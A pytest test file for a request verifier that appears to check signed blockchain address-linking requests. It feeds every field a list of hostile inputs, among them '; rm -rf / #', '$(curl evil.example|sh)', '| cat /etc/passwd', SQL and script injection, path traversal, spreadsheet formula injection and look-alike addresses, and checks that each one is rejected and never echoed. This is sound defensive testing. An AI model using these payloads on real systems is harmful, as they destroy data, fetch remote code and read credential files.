"""Hostile and broken input in every field: always a plain rejection, never an exception, never a chain read."""
import json

import pytest

import helpers as H
import verify_request as V

PAYLOADS = [
    "", " ", "0x", "; rm -rf / #", "$(curl evil.example|sh)", "`id`", "| cat /etc/passwd", "&& echo pwned", "'; DROP TABLE x;--",
    "${{ github.token }}", "${GITHUB_TOKEN}", "%0a%0d", "../../../etc/passwd", "\\..\\..\\windows",
    "[click](javascript:alert(1))", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "@everyone @admin", "# heading\n- list",
    "```\ncode\n```", "![x](https://evil.example/pixel.png)", "=cmd|' /C calc'!A0", "+1+1", "-1", "@SUM(A1)",
    '","address_2":"0x0000000000000000000000000000000000000000', '"}{"v":1', "\\u0030x", "\\\"", "\\n",
    "0х972a7a92d92796a98801a8818bcf91f1648f2f68",                     # Cyrillic "х" instead of "x"
    "0x972а7а92d92796а98801а8818bcf91f1648f2f68",                     # Cyrillic "а" instead of "a"
    "０ｘ972a7a92d92796a98801a8818bcf91f1648f2f68",                     # full-width "0x"
    "0x972a7a92d92796a98801a8818bcf91f1648f2f68​",               # zero-width space at the end
    "‮0x972a7a92d92796a98801a8818bcf91f1648f2f68",               # right-to-left override
    "0x972a7a92d92796a98801a8818bcf91f1648f2f68\x00", "\x00", "\x1b[31m", "A" * 5000, "0x" + "a" * 100000, "🙂",
    "0X972A7A92D92796A98801A8818BCF91F1648F2F68", "972a7a92d92796a98801a8818bcf91f1648f2f68", " 0x972a7a92d92796a98801a8818bcf91f1648f2f68",
]
NON_STRINGS = [None, True, False, 0, 1, -1, 1.5, 1e30, 2 ** 70, [], {}, ["0x"], {"a": 1}, [[[[[]]]]]]
FORMAT_CODES = {"too_long", "not_ascii", "not_json", "bad_keys", "not_plain_json", "bad_version", "bad_address_1", "bad_address_2",
                "bad_checksum_1", "bad_checksum_2", "bad_block_number", "bad_block_hash", "bad_evidence_tx", "bad_signature_1", "bad_signature_2", "bad_contact", "old_format"}


def rejected_for_format(w, text):
    calls = [c.calls for c in w.chains]
    r = V.verify_request(text, H.CREATED, w.chains, w.data, [])
    assert r.status == "rejected" and r.code in FORMAT_CODES, (r.status, r.code, str(text)[:80])
    assert [c.calls for c in w.chains] == calls
    for lang in ("en", "ru"):
        reply = r.text(lang)
        assert "evil.example" not in reply and "rm -rf" not in reply and "<script" not in reply    # nothing is echoed
    return r


@pytest.mark.parametrize("field", V.KEYS)
def test_hostile_value_in_each_field(w, field):
    for payload in PAYLOADS + NON_STRINGS:
        req = w.request()
        if req[field] == payload:
            continue
        req[field] = payload
        if field == "block_number" and payload == 1 and payload is not True:        # a well-formed block number:
            assert w.verify(req).code == "signature_1_other_key"                     # the signatures name another block
            continue
        rejected_for_format(w, json.dumps(req, ensure_ascii=False))
        rejected_for_format(w, json.dumps(req))                 # the same with \u escapes


@pytest.mark.parametrize("text", [
    None, 123, b"{}", "", " ", "null", "true", "1", '"text"', "[]", "[1,2]", "{}", "{", "}", "NaN", "{'v':1}",
    "[" * 3000, "{\"a\":" * 800 + "1" + "}" * 800, "9" * 5000, "﻿{}", "{}\x00",
])
def test_whole_request_that_is_not_a_request(w, text):
    rejected_for_format(w, text)


def test_structure_tricks(w):
    good = w.request()
    compact = json.dumps(good, separators=(",", ":"))
    assert w.verify(compact).status == "accepted"
    assert w.verify(json.dumps(good, indent=8).replace("\n", "\r\n")).status == "accepted"      # white space is free
    cases = {
        "unknown key": json.dumps({**good, "admin": True}),
        "missing key": json.dumps({k: v for k, v in good.items() if k != "contact_enc"}),
        "repeated key, same value": compact[:-1] + ',"address_2":"%s"}' % good["address_2"],
        "repeated key, other value first": '{"address_2":"%s",' % w.other + compact[1:],
        "repeated key, other value last": compact[:-1] + ',"address_2":"%s"}' % w.other,
        "v as 2.0": compact.replace('"v":2,', '"v":2.0,'),
        "v as 2e0": compact.replace('"v":2,', '"v":2e0,'),
        "v as string": compact.replace('"v":2,', '"v":"2",'),
        "v as true": compact.replace('"v":2,', '"v":true,'),
        "v as 1": compact.replace('"v":2,', '"v":1,'),
        "old one-signature format": compact.replace('"v":2,', '"v":1,').replace('"signature_1"', '"signature"').replace(',"signature_2":"%s"' % good["signature_2"], ""),
        "a third signature": compact[:-1] + ',"signature_3":"%s"}' % good["signature_2"],
        "signature_2 as a list of two": compact.replace('"%s"' % good["signature_2"], '["%s","%s"]' % (good["signature_2"], good["signature_1"])),
        "block as string": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":"%d"' % H.BLOCK),
        "block as float": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":%d.0' % H.BLOCK),
        "block with leading plus": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":+%d' % H.BLOCK),
        "block negative": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":-%d' % H.BLOCK),
        "block zero": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":0'),
        "block huge": compact.replace('"block_number":%d' % H.BLOCK, '"block_number":%d' % 2 ** 64),
        "escaped letter in a value": compact.replace('"0x', '"\\u0030x', 1),
        "escaped letter in a key": compact.replace('"address_1"', '"\\u0061ddress_1"'),
        "trailing junk": compact + "{}",
        "comment": compact[:-1] + "/* x */}",
        "array around": "[" + compact + "]",
        "upper-case block hash": compact.replace(good["block_hash"], "0x" + good["block_hash"][2:].upper()),
        "upper-case evidence": compact.replace(good["evidence_tx"], "0x" + good["evidence_tx"][2:].upper()),
        "signature 1 without 0x": compact.replace(good["signature_1"], good["signature_1"][2:]),
        "signature 2 without 0x": compact.replace(good["signature_2"], good["signature_2"][2:]),
        "signature 1 one byte short": compact.replace(good["signature_1"], good["signature_1"][:-2]),
        "signature 2 one byte short": compact.replace(good["signature_2"], good["signature_2"][:-2]),
        "signature 2 empty": compact.replace(good["signature_2"], ""),
        "space inside address": compact.replace(good["address_1"], good["address_1"][:10] + " " + good["address_1"][10:]),
        "too long": json.dumps(good, indent=600),
    }
    for name, text in cases.items():
        r = rejected_for_format(w, text)
        assert r.code != "accepted", name


def test_other_values_of_address_2_do_not_slip_through_a_repeated_key(w):
    # A reader that keeps the FIRST value and one that keeps the LAST would disagree here; both forms are refused.
    good = json.dumps(w.request(), separators=(",", ":"))
    for text in ('{"address_2":"%s",' % w.other + good[1:], good[:-1] + ',"address_2":"%s"}' % w.other):
        assert V.verify_request(text, H.CREATED, w.chains, w.data, []).code == "not_plain_json"
